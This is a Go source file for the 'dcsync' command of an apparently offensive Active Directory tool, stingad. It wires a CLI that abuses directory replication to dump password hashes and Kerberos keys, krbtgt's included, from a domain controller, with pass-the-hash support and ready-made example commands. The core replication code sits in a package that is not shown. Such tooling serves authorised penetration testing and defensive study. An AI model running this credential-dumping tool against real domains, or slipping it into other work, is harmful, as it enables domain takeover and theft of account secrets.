package main

import (
	"fmt"
	"os"
	"strings"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/dcsync"
)

var dcsyncCmd = &cobra.Command{
	Use:   "dcsync",
	Short: "Replicate account secrets from a DC via DRSUAPI (DCSync)",
	Long: `Abuse directory replication (MS-DRSR DRSUAPI GetNCChanges) to pull a target
account's password hashes and Kerberos keys directly from a DC — no code
execution on the DC required. Needs replication rights (DS-Replication-Get-Changes
/ -All, held by Domain Admins, DCs, and accounts granted them).

Transport is ncacn_ip_tcp via the endpoint mapper, so TCP 135 + the dynamic RPC
range on the DC must be reachable. Works with --password or --hash (pass-the-hash).`,
	Example: `  stingad -d corp.local -c 10.13.37.10 -u Administrator -p pass dcsync --account krbtgt
  stingad ... dcsync --account krbtgt,Administrator,DC01$
  stingad ... --hash <NT> dcsync --account krbtgt`,
	Run: func(cmd *cobra.Command, args []string) {
		userArg, _ := cmd.Flags().GetString("account")
		if userArg == "" {
			output.PrintError("--account is required (comma-separated sAMAccountNames, e.g. krbtgt,Administrator)")
			os.Exit(1)
		}
		var targets []string
		for _, t := range strings.Split(userArg, ",") {
			if t = strings.TrimSpace(t); t != "" {
				targets = append(targets, t)
			}
		}

		output.PrintHeader("DCSync - Directory Replication")
		output.PrintInfo("Targets: %s", strings.Join(targets, ", "))

		secrets, err := dcsync.DCSync(targets)
		if err != nil {
			output.PrintError("DCSync failed: %v", err)
			os.Exit(1)
		}
		if len(secrets) == 0 {
			output.PrintWarning("No secrets recovered")
			os.Exit(1)
		}

		output.PrintHeader("Recovered Secrets (secretsdump format)")
		for _, s := range secrets {
			fmt.Println(s.SecretsdumpLine())
		}
		output.PrintSuccess("Dumped %d account(s)", len(secrets))
	},
}

func init() {
	dcsyncCmd.Flags().String("account", "", "Target account(s), comma-separated sAMAccountNames")
	rootCmd.AddCommand(assignGroup(groupPrivesc, dcsyncCmd)...)
}
